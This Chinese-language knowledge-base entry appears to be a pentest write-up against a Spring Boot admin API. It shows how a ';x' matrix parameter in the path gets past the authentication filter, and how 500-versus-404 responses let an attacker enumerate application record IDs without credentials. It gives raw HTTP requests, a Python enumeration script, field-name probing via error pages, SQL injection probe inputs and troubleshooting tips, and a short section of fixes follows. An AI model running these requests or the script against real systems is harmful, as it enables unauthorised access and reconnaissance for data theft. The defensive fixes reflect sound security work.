# Spring Boot 管理端 PATCH /api;x/admin/apps/{id} 零凭据主键存在性枚举 + DTO 契约 oracle

> 机制层（为什么 `/api;x/admin/**` 能跳过 admin 认证过滤器）见同靶 KB：
> `spring-security-semicolon-matrix-param-first-segment-double`
> 同靶另一条「编码首段 `/%61pi` + device/wallet 存在性 oracle」见 KB：`spring-admin-percent-path-method-authz-gap-dto-leak`
> 本文只讲：过滤器被绕过后，`apps` 这个 handler 自己没校验身份，如何稳定枚举主键 + 反推 DTO 字段名。

## 一句话

`PATCH /api;x/admin/apps/{id}` 在**零凭据**下先按路径 `id` 查 `apps` 表，随后才因空 `SecurityContext` 抛 NPE：

- 记录存在 → `HTTP 500 {"code":50000,"message":"internal error","data":null}`
- 记录不存在 → `HTTP 404 {"code":40420,"message":"app not found","data":null}`

两个响应稳定可重复 ⇒ 未授权存在性 oracle，可直接枚举 `apps` 表全部真实主键。
再借 `Accept: text/html` 落到 Whitelabel 页，用「已知字段错类型=400 / 未知字段=500」反推 PATCH DTO 字段名。

## 前置条件（缺一不可）

- Spring Boot + **Spring MVC + Tomcat**（WebFlux 不适用）；
- 管理端认证是**路径前缀过滤器**，且已被首段矩阵参数 `;x` 绕过（先按 KB 969 做三条 A/B 确认）；
- `apps/{id}` 的 PATCH handler 内部**没有**方法级 `@PreAuthorize` 或身份判空，且先查库后取 SecurityContext；
- 前置 nginx/CDN 不归一化、不拒绝 `;`；
- 客户端原样发送路径：`curl --path-as-is --noproxy '*'`，或 python `http.client`；
- PATCH 必须带 `Content-Type: application/json`，否则 body 解析失败统一 50000，分叉消失。

## 复现步骤

### 0) 前置确认：认证过滤器已被绕过

```http
GET /api/admin/devices HTTP/1.1
Host: <TARGET>
Accept: application/json
```
→ `401 {"code":40110,"message":"auth required","data":null}`

```http
GET /api;x/admin/devices HTTP/1.1
Host: <TARGET>
Accept: application/json
```
→ `500 {"code":50000,...}`（已进 controller）

若 `/api;x/...` 仍 401/40101，说明分号被前置层吃掉或该实现按归一化路径匹配，本条不适用。

### 1) 两发定标：存在 vs 不存在

```http
PATCH /api;x/admin/apps/1 HTTP/1.1
Host: <TARGET>
X-Console-Request: browser-v2
Content-Type: application/json

{}
```

```http
HTTP/1.1 500 Internal Server Error
{"code":50000,"message":"internal error","data":null}
```

```http
PATCH /api;x/admin/apps/56 HTTP/1.1
Host: <TARGET>
X-Console-Request: browser-v2
Content-Type: application/json

{}
```

```http
HTTP/1.1 404 Not Found
{"code":40420,"message":"app not found","data":null}
```

> `X-Console-Request: browser-v2` 是前端约定，非必需。

### 2) 区间扫描（实测结果）

对 `id=1..2000` 逐条重复上面同形请求：

| id 范围 | 响应 | 结论 |
|---|---|---|
| `1..55` | 500 `{"code":50000}` | 应用记录存在 |
| `56..2000` | 404 `{"code":40420,"message":"app not found"}` | 不存在 |
| `0` / `-1` / `-100` / `999999999` / `2147483647` | 404 `40420` | 分叉与 `id<=0` 校验无关 |

重复采样稳定（1/41/42/55 恒 500，0/100/1000 恒 40420）。

最小扫描脚本（保留原始路径，不做归一化）：

```python
import http.client

TARGET = "<TARGET>"
for i in range(1, 2001):
    c = http.client.HTTPSConnection(TARGET, 443, timeout=10)
    c.request("PATCH", f"/api;x/admin/apps/{i}", body="{}",
              headers={"Content-Type": "application/json",
                       "Accept": "application/json"})
    r = c.getresponse()
    body = r.read(200)
    print(i, r.status, body.decode("utf-8", "replace"))
    c.close()
```

### 3) DTO 契约 oracle（必须 `Accept: text/html`）

`Accept: application/json` 分支会被自定义异常处理器统一包成 500/50000，**看不到 400 与 500 的差异**；
只有 HTML 分支落到容器 Whitelabel Error Page 才能做字段名 oracle。

| 请求体 | 状态 | 判读 |
|---|---|---|
| `{"name":{"a":1}}` | 400 Whitelabel Bad Request | `name` 是已知 String 字段，类型不符 |
| `{"unknownX":{"a":1}}` | 500 Whitelabel Internal Server Error | 未知字段被 Jackson 忽略，随后仍 NPE |

同一思路补全其余契约：

```http
POST /api;x/admin/apps HTTP/1.1
Host: <TARGET>
Content-Type: application/json

{}
```
→ `400 {"code":40001,"message":"validation failed","data":{"name":"must not be blank"}}`（PATCH/POST 共用 `name`）

```http
GET /api;x/admin/apps?page=abc HTTP/1.1
```
→ 400（`size=abc`、`enabled=abc` 同样 400）⇒ GET 过滤参数含 `page` / `size` / `enabled`。

### 4) Actuator 源站佐证（可选）

```http
GET /actuator/metrics/http.server.requests?tag=uri:/api/admin/apps/{id}
```

- `method` 标签只有 `PATCH` ⇒ 该路由只有 PATCH 映射；
- 发一次 PATCH 后 `exception:none` 与 `status:500` 的 COUNT 各 +1 ⇒ 请求确实进了 handler，不是停在过滤器。

## 判据表

| 响应 | 含义 | 动作 |
|---|---|---|
| 500 `{"code":50000}` | 已进 handler、加载到实体后空 SecurityContext NPE | 该 id **存在** |
| 404 `{"code":40420,"message":"app not found"}` | service 判空（已查库） | 该 id **不存在** |
| 400 + Whitelabel Bad Request | 已知字段类型错 | 字段名命中 |
| 500 + Whitelabel Internal Server Error | 未知字段被忽略 | 字段不存在 |
| 400 `{"code":40001,...}` | @Valid 拦截，泄露必填字段 | 收契约 |
| 401 `40110` / `40101` | 认证/设备过滤器仍在 | `;x` 绕过失效 |
| 404 `{"code":40400}` | 路由不存在 | 不是存在性 oracle |

**证伪条件**：存在 id 与不存在 id 返回同构状态码（同为 50000 或同为 40420）；或 404 无业务信封；或 `;x` 路径直接 401/404。

## 危害边界（实测无升级，别夸大为数据泄露）

1. **无字段读取**：`/api;x/admin/apps/{id}/{secret,keys,appid,config,devices,detail,logo,icon}` 全 `404 {"code":40400}`；`GET /api;x/admin/apps`（含 `?page=&size=&enabled=` 各种组合）全 500/50000（空 SecurityContext NPE）。不返回名称、`appId` UUID、secret。
2. **无写入/创建**：`PATCH .../apps/1` 带完整 DTO `{"name":"x","enabled":true}` 仍 500；`POST .../apps {"name":"x","enabled":true}` 500；随后复查 `id=56..62` 仍全部 40420 ⇒ NPE 发生在持久化之前，行数无变化、无盲写落库。
3. **不可 SQLi**：路径 id 只吃纯整数，`1.0` / `1e0` / `+1` / `01` / `0x1` / `1;` / `1 or 1=1` / `1'` 统一落 500/50000（类型转换异常被统一封装）。
4. **只有 PATCH 映射**：`OPTIONS /api;x/admin/apps/1` → `200 Allow: PATCH,OPTIONS`；GET/PUT/DELETE/POST 同路由在 JSON 分支被统一 50000，HTML 分支 GET → 405。
5. **交叉面**：`/api;x/admin/ipa/presets/1`、`/1/logo` → 403 40310；`/api;x/admin/chat-tools/telegram`、`/ipa/tasks` → 403 40310；`/summary`、`/balance-report`、`/users`、`/devices` → 500。

**利用定位**：证明 `apps` 表有 55 条记录并给出 PATCH DTO（`name`/`enabled`）与 GET 参数（`page`/`size`/`enabled`）契约。要拿到 `appId` UUID / secret，仍需先取得后台管理员凭据或数据库访问；届时用这里的主键范围与契约直接定向取数，省掉盲猜。

## 修复建议

1. 反向代理/Tomcat 层统一路径规范化（拒绝含 `;`、重复斜杠、点段的 `/api` 前缀），并让认证过滤器与路由使用同一规范化路径。
2. `/api/admin/**` 全部 handler 加方法级 `@PreAuthorize`，且鉴权**先于**任何数据库查询；`Authentication == null` 时直接 401，不要抛 NPE。
3. 业务异常与参数异常分离：40420 这类业务错误不应借「500 vs 404」泄露记录存在性；对外统一错误码/状态。
4. 关闭或限制 Actuator（至少 `/actuator/metrics` 不应匿名可读）。

## 失败时的常见原因

1. 漏 `Content-Type: application/json` → 全 50000，分叉消失。
2. 客户端归一化：curl 未加 `--path-as-is`、requests/urllib3 改写路径 → 401/404 假阴性。用 `curl -v` 核对 request line 或改 `http.client`。
3. 只发 `Accept: application/json` 做字段 oracle → 恒 50000，看不到 400。
4. 把纯 404/40400 当业务不存在：必须看是否带 `{"code":40420,"message":"app not found"}` 信封。
5. 走本地代理/TUN/fake-IP 拿到缓存响应：`--noproxy '*'`、`trust_env=False`。
6. 未做 `0`/负数/`2^31-1` 对照，把参数校验分叉误判成查库分叉。
7. 跨目标不可套结论：换目标必须重跑「基线 401 / `;x` 非 401 / id=1 vs 一个大 id」三条 A/B。